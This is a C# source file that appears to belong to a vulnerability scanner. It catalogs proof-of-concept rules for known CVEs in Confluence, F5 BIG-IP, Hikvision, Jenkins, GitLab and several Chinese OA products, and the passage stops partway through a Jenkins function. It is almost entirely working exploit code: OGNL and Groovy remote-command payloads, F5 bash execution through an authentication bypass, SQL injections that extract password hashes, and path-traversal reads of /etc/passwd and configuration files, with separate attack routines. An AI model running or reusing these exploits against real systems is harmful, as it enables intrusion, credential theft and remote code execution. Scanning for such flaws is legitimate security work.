using System.IO.Compression;
using System.Text;
using System.Text.Json;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class WebCatalog
{
    private const string LinuxAgent = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/41.0.2227.0 Safari/537.36";
    private const string FirefoxAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:92.0) Gecko/20100101 Firefox/92.0";
    private const string ConfluencePrefix = "/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22";
    private const string ConfluenceSuffix = "%22%29.getInputStream%28%29%2C%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/";
    private const string JenkinsEndpoint = "/descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript";
    private static readonly string[] Vmware22954Paths =
    [
        "/catalog-portal/ui?code=&deviceType=", "/catalog-portal/ui?code=&deviceUdid=",
        "/catalog-portal/hub-ui?deviceType=", "/catalog-portal/hub-ui?deviceUdid=",
        "/catalog-portal/hub-ui/byob?deviceType=", "/catalog-portal/hub-ui/byob?deviceUdid=",
        "/catalog-portal/ui/oauth/verify?error=&deviceType=", "/catalog-portal/ui/oauth/verify?error=&deviceUdid=",
        "/catalog-portal/ui/oauth/verify?code=&deviceType=", "/catalog-portal/ui/oauth/verify?code=&deviceUdid=",
    ];

    public static readonly IReadOnlyList<PocRule> Rules =
    [
        PocRules.Rule("web/atlassian/CVE_2022_26134.py", "web", "Atlassian Confluence 远程代码执行(CVE-2022-26134)",
            "https://mp.weixin.qq.com/s/L9zZdynW5bRaGESapw0oeA, https://github.com/jbaines-r7/through_the_wire",
            ConfluenceVerifyAsync, ConfluenceAttackAsync)
            .Document("verify/attack", "GET", ConfluencePrefix + "{command}" + ConfluenceSuffix,
                "登录页 HTTP 200；利用请求 HTTP 302 且 X-Cmd-Response 非空"),
        PocRules.Rule("web/CVE_2021_22205.py", "web", "CVE-2021-22205 GitLab 未授权RCE",
            "https://blog.csdn.net/qq_51524329/article/details/121051714,https://github.com/r0eXpeR/CVE-2021-22205",
            GitLabVerifyAsync)
            .Document("verify", "POST", "/uploads/user", "登录页取得 CSRF 与会话；上传 DjVu 后响应包含 Failed to process image",
                body: "内嵌 GitLab DjVu multipart（906 字节）"),
        PocRules.Send("web/dahua/CVE_2021_33044.py", "web", "Dahua IPC/VTH/VTO devices Authentication Bypas(CVE-2021-33044)",
            "xkinfoscan-main/config/sword/web/dahua/CVE_2021_33044.py", "GET", "/RPC2_Login",
            "{\"id\": 1, \"method\": \"global.login\", \"params\": {\"authorityType\": \"Default\", \"clientType\": \"NetKeyboard\", \"loginType\": \"Direct\", \"password\": \"Not Used\", \"passwordType\": \"Default\", \"userName\": \"admin\"}, \"session\": 0}",
            "^\\{\"id\":1,\"params\":\\{\"keepAliveInterval\":60\\},\"result\":true,\"session\":\".+\"\\}", true, 200,
            PocRules.Headers("User-Agent", LinuxAgent)),
        PocRules.Rule("web/discuz/discuz67x_rce.py", "web", "Discuz!6.x7.x全局变量防御绕过-命令执行",
            "https://blog.csdn.net/haha13l4/article/details/95949416", DiscuzVerifyAsync, DiscuzAttackAsync)
            .Document("verify", "GET", "/viewthread.php?tid=1", "首页含 discuz；GLOBALS Cookie 请求后含 PHP Version"),
        PocRules.Rule("web/f5/CVE_2022_1388.py", "web", "CVE-2022-1388 F5-BIGIP iControl REST绕过授权访问漏洞",
            "https://github.com/horizon3ai/CVE-2022-1388/blob/main/CVE-2022-1388.py, https://github.com/0xf4n9x/CVE-2022-1388/blob/main/CVE-2022-1388.py",
            F5VerifyAsync, F5AttackAsync)
            .Document("verify/attack", "POST", "/mgmt/tm/util/bash", "HTTP 200 且同时包含 commandResult 与 tm:util:bash:runstate",
                F5Headers(true), "{\"command\":\"run\",\"utilCmdArgs\":\"-c '{command}'\"}"),
        PocRules.Rule("web/h2database/h2console_unauth.py", "web", "H2-Database-Console 未授权访问",
            "https://blog.csdn.net/weixin_45366453/article/details/125525496, https://blog.csdn.net/zy15667076526/article/details/111413979",
            async execution =>
            {
                var response = await execution.GetAsync("/h2-console/login.jsp", PocRules.Headers("User-Agent", FirefoxAgent)).ConfigureAwait(false);
                var matched = response.StatusCode == 200 && response.Text.Contains("Welcome to H2", StringComparison.Ordinal)
                    && response.Text.Contains("H2 Console", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "H2 控制台无需认证" : "未同时满足 H2 控制台指纹", response);
            }).Document("verify", "GET", "/h2-console/login.jsp", "HTTP 200 且包含 Welcome to H2、H2 Console"),
        PocRules.Rule("web/h3c/h3c_imc_rce.py", "web", "H3C IMC dynamiccontent.properties.xhtm 远程命令执行",
            "https://mp.weixin.qq.com/s/BP9_H3lpluqIwL5OMIJlIw", H3CVerifyAsync, H3CAttackAsync)
            .Document("verify/attack", "POST", "/imc/javax.faces.resource/dynamiccontent.properties.xhtml",
                "selfservice/login.jsf 指纹匹配；verify 响应含 asdfgyhjikelxmwox", body: WebPayloads.H3CPrefix + "{command}"),
        PocRules.Rule("web/hikvision/CVE_2017_7921.py", "web", "海康威视 未授权访问(CVE-2017-7921)",
            "https://www.likecs.com/show-438911.htmlhttps://github.com/WormChickenWizard/hikvision-decrypter",
            Hikvision2017VerifyAsync, Hikvision2017AttackAsync)
            .Document("verify", "GET", "/Security/users?auth=YWRtaW46MTEK", "首页 ETag 非空；HTTP 200 且包含 userName 与 hikvision.com")
            .Document("attack", "GET", "/onvif-http/snapshot?auth=YWRtaW46MTEK | /System/configurationFile?auth=YWRtaW46MTEK", "记录三类未授权资源的实际响应"),
        PocRules.Rule("web/hikvision/CVE_2021_36260.py", "web", "海康威视 未授权RCE(CVE-2021-36260)",
            "https://www.exploit-db.com/exploits/50441", Hikvision2021VerifyAsync, Hikvision2021AttackAsync)
            .Document("verify/attack", "PUT", "/SDK/webLanguage", "PUT HTTP 500，随后 /cmd.txt HTTP 200 且包含命令标记/输出",
                body: "<?xml version=\"1.0\" encoding=\"UTF-8\"?><language>$({command}>webLib/cmd.txt)</language>"),
        PocRules.Rule("web/jenkins/CVE_2018_1000861.py", "web", "Jenkins远程命令执行漏洞(CVE-2018-1000861)",
            "https://github.com/orangetw/awesome-jenkins-rce-2019/blob/master/exp.py", JenkinsVerifyAsync, JenkinsAttackAsync)
            .Document("verify/attack", "GET", JenkinsEndpoint + "?sandbox=True&value={Groovy hex command}", "指纹与端点检查通过，最终 HTTP 200"),
        PocRules.Rule("web/landray/landray_oa_custom_jsp_fileread.py", "web", "蓝凌OA custom.jsp 任意文件读取漏洞",
            "https://mp.weixin.qq.com/s/TkUZXKgfEOVqoHKBr3kNdw", LandrayVerifyAsync)
            .Document("verify", "POST", "/sys/ui/extend/varkind/custom.jsp", "入口 HTTP 500 且含 /sys/ui/extend/；Linux 响应匹配 root:.*:0:0 或 Windows 响应含 for 16-bit app support",
                body: "var={\"body\":{\"file\":\"file:///etc/passwd\"}} | var={\"body\":{\"file\":\"file:///c://windows/win.ini\"}}"),
        PocRules.FirstGet("web/seeyon/seeyon_a6_sqli.py", "web", "致远OA A6 sql注入漏洞",
            "https://www.cnblogs.com/AtesetEnginner/p/12106741.html",
            [
                "/ext/trafaxserver/ExtnoManage/setextno.jsp?user_ids=(17)%20UnIoN%20SeLeCt%201,2,md5(1234),1%23",
                "/common/js/menu/test.jsp?doType=101&S1=SeLeCt%20Md5(1234)",
                "/HJ/iSignatureHtmlServer.jsp?COMMAND=DELESIGNATURE&DOCUMENTID=1&SIGNATUREID=2%27AnD%20(SeLeCt%201%20FrOm%20(SeLeCt%20CoUnT(*),CoNcaT(Md5(1234),FlOoR(RaNd(0)*2))x%20FrOm%20InFoRmAtIoN_ScHeMa.TaBlEs%20GrOuP%20By%20x)a)%23",
                "/ext/trafaxserver/ToSendFax/messageViewer.jsp?fax_id=-1'UnIoN%20AlL%20SeLeCt%20NULL,Md5(1234),NULL,NULL%23",
                "/ext/trafaxserver/SendFax/resend.jsp?fax_ids=(1)%20AnD%201=2%20UnIon%20SeLeCt%20Md5(1234)%20--",
            ], "81dc9bdb52d04dc20036dbd8313ed055|52d04dc20036dbd8", true),
        PocRules.Get("web/seeyon/seeyon_get_sessionslist.py", "web", "致远OA Session泄漏漏洞(后台可getshell)",
            "https://www.zhihuifly.com/t/topic/3345, https://www.seebug.org/vuldb/ssvid-93312",
            "/yyoa/ext/https/getSessionList.jsp?cmd=getAll", "[0-9A-Z]{32}", true, 200,
            PocRules.Headers("User-Agent", LinuxAgent)),
        PocRules.Rule("web/seeyon/seeyon_oa_a8_htmlofficeservlet_getshell.py", "web", "致远 OA A8 htmlofficeservlet getshell 漏洞",
            "http://wyb0.com/posts/2019/seeyon-htmlofficeservlet-getshell/", async execution =>
            {
                var response = await execution.GetAsync("/seeyon/htmlofficeservlet").ConfigureAwait(false);
                var matched = response.Text.Contains("DBSTEP", StringComparison.Ordinal) && response.Text.Contains("htmoffice", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "htmlofficeservlet 指纹匹配" : "DBSTEP/htmoffice 指纹不完整", response);
            }).Document("verify", "GET", "/seeyon/htmlofficeservlet", "同时包含 DBSTEP 与 htmoffice"),
        PocRules.Rule("web/seeyon/seeyon_thirdpartycontroller_getshell.py", "web", "致远OA Session泄露(thirdpartyController.do)",
            "https://www.cnblogs.com/nul1/p/14749349.html, https://blog.csdn.net/maverickpig/article/details/118916085",
            async execution =>
            {
                const string body = "method=access&enc=TT5uZnR0YmhmL21qb2wvZXBkL2dwbWVmcy9wcWZvJ04+LjgzODQxNDMxMjQzNDU4NTkyNzknVT4zNjk0NzI5NDo3MjU4&clientPath=127.0.0.1";
                var response = await execution.SendAsync("POST", "/seeyon/thirdpartyController.do", body,
                    PocRules.Headers("User-Agent", LinuxAgent)).ConfigureAwait(false);
                var cookie = response.Header("Set-Cookie");
                var matched = response.StatusCode == 200 && cookie.Contains("seeyon", StringComparison.OrdinalIgnoreCase)
                    && cookie.Contains("JSESSIONID", StringComparison.OrdinalIgnoreCase);
                var outcome = PocOutcome.From(matched, matched ? "第三方接口泄露 seeyon JSESSIONID" : "未获得预期会话 Cookie", response);
                outcome.Data["session"] = cookie;
                return outcome;
            }).Document("verify", "POST", "/seeyon/thirdpartyController.do", "HTTP 200 且 Set-Cookie 同时包含 seeyon、JSESSIONID"),
        PocRules.Rule("web/tongda/tongda_oa_fake_user.py", "web", "通达OA 任意用户登录漏洞",
            "https://github.com/NS-Sp4ce/TongDaOA-Fake-User/blob/master/POC.py", TongdaFakeVerifyAsync, TongdaFakeAttackAsync)
            .Document("verify/attack", "GET/POST", "V11: /general/login_code.php + /logincheck_code.php；2017: /ispirit/login_code.php + /general/login_code_scan.php + /ispirit/login_code_check.php",
                "取得 Set-Cookie 且 /general/index.php 不含用户未登录/重新登录"),
        PocRules.Rule("web/tongda/tongda_sqli_getdata_php.py", "web", "通达OA sql注入(/general/reportshop/utils/get_datas.php)",
            "https://forum.butian.net/share/278", async execution =>
            {
                const string path = "/general/reportshop/utils/get_datas.php";
                const string query = "?USER_ID=OfficeTask&PASSWORD=&col=1,1&tab=5%20whe\\re%201={`\\=%27`%201}%20un\\ion%20(s\\elect%20uid,sid%20fr\\om%20user_online%20whe\\re%201\\={`=`%201})--%20%27";
                var first = await execution.GetAsync(path).ConfigureAwait(false);
                if (first.StatusCode != 200 || !first.Text.Contains("未指定业务", StringComparison.Ordinal))
                    return PocOutcome.No("基础接口未返回未指定业务", first);
                var second = await execution.GetAsync(path + query).ConfigureAwait(false);
                var matched = second.StatusCode == 200 && execution.Match("[a-z0-9]{26}", second.Text);
                return PocOutcome.From(matched, matched ? "注入响应包含 26 位会话标识" : "注入响应未匹配会话标识", second);
            }).Document("verify", "GET", "/general/reportshop/utils/get_datas.php?USER_ID=OfficeTask&...user_online...", "基础响应含未指定业务；注入响应 HTTP 200 且匹配 [a-z0-9]{26}"),
        PocRules.Rule("web/tongda/tongda_videofile_fileread.py", "web", "通达OA v2017 video_file.php 任意文件下载漏洞",
            "http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20video_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html",
            async execution =>
            {
                const string path = "/general/mytable/intel_view/video_file.php?MEDIA_DIR=../../../inc/&MEDIA_NAME=oa_config.php";
                var response = await execution.GetAsync(path, PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:103.0) Gecko/20100101 Firefox/103.0")).ConfigureAwait(false);
                var matched = response.StatusCode == 200 && response.Text.Contains("$ROOT_PATH=getenv(\"DOCUMENT_ROOT\");", StringComparison.Ordinal)
                    && response.Text.Contains("$ATTACH_PATH=$ROOT_PATH.\"attachment/\";", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "读取到 oa_config.php 特征" : "未读取到预期配置内容", response);
            }).Document("verify", "GET", "/general/mytable/intel_view/video_file.php?MEDIA_DIR=../../../inc/&MEDIA_NAME=oa_config.php", "HTTP 200 且包含 ROOT_PATH、ATTACH_PATH 配置语句"),
        PocRules.Rule("web/ueditor_1433_parsing_vulnerabilitly.py", "web", "Ueditor编辑器1.4.3.3 解析漏洞",
            "https://www.cnblogs.com/hei-zi/p/13394764.html", UeditorVerifyAsync, UeditorAttackAsync)
            .Document("verify/attack", "POST", "/ueditor/net/controller.ashx?action=catchimage", "入口提示没有指定抓取源；source[] 远程图片响应包含 url 字段",
                body: "source[]={remote-image-url}?1=1.aspx"),
        PocRules.Rule("web/vmware/CVE_2021_21972.py", "web", "CVE-2021-21972 vSphere Client RCE",
            "https://github.com/QmF0c3UK/CVE-2021-21972-vCenter-6.5-7.0-RCE-POC/blob/main/CVE-2021-21972.py, https://github.com/0xAgun/CVE-2021-40870/blob/main/poc.py",
            async execution =>
            {
                var version = await execution.GetAsync("/sdk/vimServiceVersions.xml").ConfigureAwait(false);
                if (!execution.Match("<version>.+</version>", version.Text)) return PocOutcome.No("未识别 vSphere 版本 XML", version);
                var response = await execution.GetAsync("/ui/vropspluginui/rest/services/uploadova").ConfigureAwait(false);
                var matched = response.StatusCode == 405 && response.Text.Contains("Method Not Allowed", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "uploadova 端点存在且拒绝 GET" : "uploadova 未返回预期 405", response);
            }).Document("verify", "GET", "/ui/vropspluginui/rest/services/uploadova", "版本 XML 含 version；端点 HTTP 405 且含 Method Not Allowed"),
        PocRules.Rule("web/vmware/CVE_2022_22954.py", "web", "VMware Workspace ONE Access SSTI 漏洞(CVE-2022-22954)",
            "https://github.com/bewhale/CVE-2022-22954/blob/main/CVE-2022-22954.py", Vmware22954VerifyAsync, Vmware22954AttackAsync)
            .Document("verify", "GET", string.Join(" | ", Vmware22954Paths) + "{freemarker Execute whoami}", "HTTP 400 且包含 Authorization context/Cannot run program/FreeMarker template error")
            .Document("attack", "GET", "Freemarker ObjectConstructor FileOutputStream 写入随机 JSP", "随后访问 /jersey/manager/api/images/2907/{random}.jsp HTTP 200"),
        PocRules.Rule("web/weaver/CNVD_2019_32204.py", "web", "泛微OA Bsh 远程代码执行漏洞 CNVD-2019-32204",
            "https://www.cnblogs.com/yyhuni/p/14544814.html, https://blog.csdn.net/dust_hk/article/details/101621462",
            async execution =>
            {
                const string body = "bsh.script=\\u0065\\u0078\\u0065\\u0063(\"whoami\");&bsh.servlet.output=raw";
                var response = await execution.SendAsync("POST", "weaver/bsh.servlet.BshServlet", body).ConfigureAwait(false);
                var matched = response.Text.Contains("BeanShell", StringComparison.Ordinal) && !response.Text.Contains(";</script>", StringComparison.Ordinal)
                    && !response.Text.Contains("Login.jsp", StringComparison.Ordinal) && !response.Text.Contains("Error", StringComparison.Ordinal)
                    && !response.Text.Contains("<head>", StringComparison.Ordinal);
                return PocOutcome.From(matched, matched ? "BeanShell 原始输出条件匹配" : "响应包含拦截/错误指纹或缺少 BeanShell", response);
            }).Document("verify", "POST", "weaver/bsh.servlet.BshServlet", "含 BeanShell，且不含 ;</script>、Login.jsp、Error、<head>"),
        PocRules.Rule("web/weaver/CNVD_2019_34241.py", "web", "泛微OA WorkflowCenterTreeData接口注入(限oracle数据库)",
            "https://zhuanlan.zhihu.com/p/86082614", async execution =>
            {
                var body = OracleTreePayload;
                var response = await execution.SendAsync("POST", "mobile/browser/WorkflowCenterTreeData.jsp?node=wftype_1&scope=2333", body).ConfigureAwait(false);
                var matched = response.StatusCode == 200 && execution.Match(@"\[\{.+\}\]", response.Text, true);
                var outcome = PocOutcome.From(matched, matched ? "Oracle 注入返回 JSON 数组" : "未返回预期 JSON 数组", response);
                outcome.Data["payload"] = body;
                return outcome;
            }).Document("verify", "POST", "mobile/browser/WorkflowCenterTreeData.jsp?node=wftype_1&scope=2333", "HTTP 200 且匹配 \\[\\{.+\\}\\]", body: OracleTreePayload),
        PocRules.Rule("web/weaver/CNVD_2021_49104.py", "web", "CNVD-2021-49104——泛微E-Office文件上传漏洞",
            "https://blog.csdn.net/weixin_44309905/article/details/121588557", EOfficeVerifyAsync)
            .Document("verify", "POST", "/general/index/UploadFile.php?m=uploadPicture&uploadType=eoffice_logo&userId=", "上传 test.php 后 /images/logo/logo-eoffice.php HTTP 200 且含 PHP Version"),
        PocRules.Rule("web/weaver/e_cology_v8_sqli.py", "web", "泛微OA V8前台Sql注入",
            "https://blog.csdn.net/weixin_43227251/article/details/115653646", async execution =>
            {
                const string path = "/js/hrm/getdata.jsp?cmd=getSelectAllId&sql=select%20password%20as%20id%20from%20HrmResourceManager";
                var response = await execution.GetAsync(path).ConfigureAwait(false);
                var control = await execution.GetAsync("/js/hrm/getdata.jsp?cmd=getSelectAllId&sql=select%201234%20as%20id").ConfigureAwait(false);
                var matched = response.StatusCode == 200 && !response.Text.Contains("html", StringComparison.Ordinal) && control.Text.Contains("1234", StringComparison.Ordinal);
                var outcome = PocOutcome.From(matched, matched ? "注入接口可返回 sysadmin 密码散列" : "注入或控制请求未满足条件", response);
                outcome.Data["user"] = "sysadmin";
                outcome.Data["control_status"] = control.StatusCode.ToString();
                return outcome;
            }).Document("verify", "GET", "/js/hrm/getdata.jsp?cmd=getSelectAllId&sql=select%20password%20as%20id%20from%20HrmResourceManager", "密码请求 HTTP 200 且不含 html；select 1234 控制请求包含 1234"),
        PocRules.Rule("web/weaver/e_cology_workflowservicexml_rce.py", "web", "泛微 OA WorkflowServiceXml RCE",
            "https://www.o2oxy.cn/3561.html", WorkflowServiceVerifyAsync)
            .Document("verify", "POST", "/services%20/WorkflowServiceXml", "响应含 &error= 与 Auth=；逆序 Base64 解码获得 whoami 输出", body: "内嵌 51055 字节 SOAP/XML 实体报文"),
        PocRules.Rule("web/weaver/weaver_common_ctrl_upload.py", "web", "泛微OA weaver.common.Ctrl 任意文件上传漏洞",
            "https://mp.weixin.qq.com/s/ePYRFPfu-pvWMKSiffporA, https://www.xpshuai.cn/posts/20282/", WeaverCommonVerifyAsync)
            .Document("verify", "POST", "weaver/weaver.common.Ctrl/.css?arg0=com.cloudstore.api.service.Service_CheckApp&arg1=validateApp", "内存 ZIP 上传后 cloudstore/TestFile_weaver_common_ctrl_upload.txt 含 yhsnksianksxouwyqnalifhasdnslxzhdydklosicys"),
        PocRules.Get("web/weaver/weaver_ecology_getsqldata_sqli.py", "web", "Weaver-E-Cology-getSqlData-sqli",
            "https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/oa/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEOA%20E-Cology%20getSqlData%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md",
            "/Api/portal/elementEcodeAddon/getSqlData?sql=select%20@@version", "(?s)(?=.*Microsoft SQL Server)(?=.*status\":true)", true, 200),
        PocRules.Get("web/wordpress/CVE_2018_7422.py", "web", "CVE-2018-7422 WordPress Site Editor < 1.1.1 Local File Inclusion(LFI)",
            "https://blog.csdn.net/weixin_47311099/article/details/122854894, http://cve.scap.org.cn/vuln/VH-CVE-2018-7422",
            "/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/passwd",
            "(?s)(?=.*root:x:0:0)(?=.*\"success\":true)", true),
        PocRules.Rule("web/yongyou/yongyou_nc-find-web_fileread.py", "web", "用友NC 任意文件读取(/NCFindWeb)",
            "xkinfoscan-main/config/sword/web/yongyou/yongyou_nc-find-web_fileread.py", async execution =>
            {
                var first = await execution.GetAsync("", PocRules.Headers("User-Agent", LinuxAgent)).ConfigureAwait(false);
                if (first.StatusCode != 200 || !first.Text.Contains("ufida", StringComparison.Ordinal)) return PocOutcome.No("首页未识别 ufida", first);
                var second = await execution.GetAsync("/NCFindWeb?service=IPreAlertConfigService&filename=/").ConfigureAwait(false);
                var matched = second.StatusCode == 200 && execution.Match(@".+\.jsp", second.Text);
                return PocOutcome.From(matched, matched ? "NCFindWeb 第二响应列出 JSP 文件" : "NCFindWeb 第二响应未列出 JSP 文件", second);
            }).Document("verify", "GET", "/NCFindWeb?service=IPreAlertConfigService&filename=/", "首页 HTTP 200 且含 ufida；第二响应 HTTP 200 且匹配 .+\\.jsp"),
        PocRules.Rule("web/zabbix/CVE_2022_23131.py", "web", "Zabbix SAML 未授权访问(CVE-2022-23131)",
            "https://github.com/Mr-xn/cve-2022-23131, https://www.secpulse.com/archives/179601.html", ZabbixVerifyAsync)
            .Document("verify", "GET", "/", "HTTP 200，zbx_session 可解码且包含 sessionid/sign；生成 Admin SAML Cookie"),
    ];

    private static string OracleTreePayload => "formids=11111111111)))" + string.Concat(Enumerable.Repeat("%0a%0d", 360))
        + "union select NULL,value from v$parameter order by (((1";

    private static async Task<PocOutcome> ConfluenceVerifyAsync(PocExecution execution)
    {
        var login = await execution.GetAsync("/login.action").ConfigureAwait(false);
        if (login.StatusCode != 200) return PocOutcome.No("Confluence 登录页未返回 HTTP 200", login);
        var version = execution.Capture("<span id='footer-build-information'>.*</span>", login.Text);
        if (version.Contains("'>", StringComparison.Ordinal)) version = version.Split("'>")[1].Split("</")[0];
        var response = await execution.GetAsync(ConfluencePrefix + PocText.UrlEncode("whoami") + ConfluenceSuffix,
            PocRules.Headers("Content-Type", "application/x-www-form-urlencoded", "Accept", "*/*")).ConfigureAwait(false);
        var commandOutput = response.Header("X-Cmd-Response");
        var matched = response.StatusCode == 302 && commandOutput.Length > 0;
        var outcome = PocOutcome.From(matched, matched ? "Confluence OGNL 命令结果响应头非空" : "未获得 302 与 X-Cmd-Response", response);
        outcome.Data["version"] = version;
        outcome.Data["command_output"] = commandOutput;
        return outcome;
    }

    private static async Task<PocOutcome> GitLabVerifyAsync(PocExecution execution)
    {
        var login = await execution.GetAsync("/users/sign_in").ConfigureAwait(false);
        var token = execution.Capture("<meta[^>]+name=[\"']csrf-token[\"'][^>]+content=[\"']([^\"']+)", login.Text);
        if (token.Length == 0) token = execution.Capture("<meta[^>]+content=[\"']([^\"']+)[\"'][^>]+name=[\"']csrf-token[\"']", login.Text);
        if (token.Length == 0) return PocOutcome.No("未从 GitLab 登录页取得 CSRF Token", login);
        var headers = PocRules.Headers("User-Agent", LinuxAgent, "Connection", "close", "X-CSRF-Token", token,
            "Accept-Encoding", "gzip, deflate", "Cookie", CookieHeader(login));
        var response = await execution.SendAsync("POST", "/uploads/user", WebPayloads.GitLabMultipart, headers,
            "multipart/form-data; boundary=----WebKitFormBoundaryIMv3mxRg59TkFSX5").ConfigureAwait(false);
        var matched = response.Text.Contains("Failed to process image", StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "GitLab 返回 DjVu 图片处理失败特征" : "未返回 Failed to process image", response);
        outcome.Data["csrf_token"] = token;
        return outcome;
    }

    private static async Task<PocOutcome> DiscuzVerifyAsync(PocExecution execution)
    {
        const string path = "/viewthread.php?tid=1";
        var first = await execution.GetAsync(path, PocRules.Headers("User-Agent", LinuxAgent)).ConfigureAwait(false);
        if (!first.Text.Contains("discuz", StringComparison.OrdinalIgnoreCase)) return PocOutcome.No("未识别 Discuz 指纹", first);
        var response = await execution.GetAsync(path, PocRules.Headers("User-Agent", LinuxAgent, "Cookie",
            "GLOBALS[_DCACHE][smilies][searcharray]=/.*/eui; GLOBALS[_DCACHE][smilies][replacearray]=phpinfo()")).ConfigureAwait(false);
        var matched = response.Text.Contains("PHP Version", StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "GLOBALS Cookie 触发 phpinfo" : "未获得 PHP Version", response);
    }

    private static Dictionary<string, string> F5Headers(bool host) => new(PocRules.Headers(
        "Authorization", "Basic YWRtaW46aG9yaXpvbjM=", "X-F5-Auth-Token", "asdf", "Connection", "X-F5-Auth-Token",
        "Content-Type", "application/json", "Host", host ? "127.0.0.1" : ""));

    private static async Task<PocOutcome> F5VerifyAsync(PocExecution execution) => await F5CommandAsync(execution, "id", true).ConfigureAwait(false);

    private static async Task<PocOutcome> F5CommandAsync(PocExecution execution, string command, bool fingerprintHost)
    {
        var headers = F5Headers(fingerprintHost);
        if (!fingerprintHost) headers.Remove("Host");
        var body = JsonSerializer.Serialize(new { command = "run", utilCmdArgs = "-c '" + command + "'" });
        var response = await execution.SendAsync("POST", "/mgmt/tm/util/bash", body, headers, "application/json").ConfigureAwait(false);
        var matched = response.StatusCode == 200 && response.Text.Contains("commandResult", StringComparison.Ordinal)
            && response.Text.Contains("tm:util:bash:runstate", StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "F5 bash 命令请求成功" : "F5 bash 响应未满足成功条件", response);
        outcome.Data["command"] = command;
        outcome.Data["payload"] = body;
        outcome.Data["command_output"] = execution.Capture("\"commandResult\"\\s*:\\s*\"((?:\\\\.|[^\"])*)\"", response.Text);
        return outcome;
    }

    private static async Task<PocOutcome> H3CVerifyAsync(PocExecution execution)
    {
        var login = await execution.GetAsync("selfservice/login.jsf").ConfigureAwait(false);
        if (login.StatusCode != 200 || !execution.Match("selfservice|新华三|h3c", login.Text)) return PocOutcome.No("未识别 H3C IMC 登录指纹", login);
        const string flag = "asdfgyhjikelxmwox";
        var response = await execution.SendAsync("POST", "/imc/javax.faces.resource/dynamiccontent.properties.xhtml",
            WebPayloads.H3CPrefix + "echo " + flag).ConfigureAwait(false);
        var matched = response.StatusCode == 200 && response.Text.Contains(flag, StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "H3C IMC 返回命令标记" : "H3C IMC 未返回命令标记", response);
    }

    private static async Task<PocOutcome> Hikvision2017VerifyAsync(PocExecution execution)
    {
        var finger = await execution.GetAsync().ConfigureAwait(false);
        if (finger.Header("ETag").Length == 0) return PocOutcome.No("首页未提供 ETag", finger);
        var response = await execution.GetAsync("/Security/users?auth=YWRtaW46MTEK").ConfigureAwait(false);
        var matched = response.StatusCode == 200 && execution.Match("<userName>.+</userName>", response.Text)
            && response.Text.Contains("hikvision.com", StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "未授权读取到 Hikvision 用户列表" : "用户列表响应未满足条件", response);
    }

    private static async Task<PocOutcome> Hikvision2021VerifyAsync(PocExecution execution)
    {
        var finger = await execution.GetAsync().ConfigureAwait(false);
        if (finger.Header("ETag").Length == 0) return PocOutcome.No("首页未提供 ETag", finger);
        var token = PocText.Token(20);
        return await Hikvision2021CommandAsync(execution, "echo " + token, token, true).ConfigureAwait(false);
    }

    private static async Task<PocOutcome> Hikvision2021CommandAsync(PocExecution execution, string command, string token, bool verify)
    {
        var body = "<?xml version=\"1.0\" encoding=\"UTF-8\"?><language>$(" + command + ">webLib/cmd.txt)</language>";
        var headers = PocRules.Headers("X-Requested-With", "XMLHttpRequest", "Content-Type", "application/x-www-form-urlencoded");
        var put = await execution.SendAsync("PUT", "/SDK/webLanguage", body, headers).ConfigureAwait(false);
        var output = await execution.GetAsync("/cmd.txt", headers).ConfigureAwait(false);
        var matched = (!verify || put.StatusCode == 500) && output.StatusCode == 200 && (!verify || output.Text.Contains(token, StringComparison.Ordinal));
        var outcome = PocOutcome.From(matched, matched ? "海康命令输出文件包含预期内容" : "PUT 或命令输出文件未满足条件", output);
        outcome.Data["command"] = command;
        outcome.Data["put_status"] = put.StatusCode.ToString();
        outcome.Data["payload"] = body;
        return outcome;
    }

    private static async Task<PocOutcome> JenkinsVerifyAsync(PocExecution execution)
    {
        var home = await execution.GetAsync().ConfigureAwait(false);
        var headers = string.Join(";", home.Headers.Select(pair => pair.Key + "=" + pair.Value));
        if (home.StatusCode != 200 || !headers.Contains("Jenkins", StringComparison.OrdinalIgnoreCase)
            || !home.Text.Contains("adjuncts", StringComparison.Ordinal)) return PocOutcome.No("Jenkins 指纹不完整", home);
        var endpoint = await execution.GetAsync(JenkinsEndpoint).ConfigureAwait(false);
        if (endpoint.StatusCode == 404) return PocOutcome.No("checkScript 端点不存在", endpoint);
        return await JenkinsCommandAsync(execution, "whoami").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> JenkinsCommandAsync(PocExecution execution, string command)
    {
        var hex = Convert.ToHexString(Encoding.UTF8.GetBytes(command)).ToLowerInvariant();
        var groovy = "public class x{public x(){new String(\"" + hex + "\".decodeHex()).execute()}}";
        var path = JenkinsEndpoint + "?sandbox=True&value=" + PocText.UrlEncode(groovy);
        var response = await execution.GetAsync(path).ConfigureAwait(false);
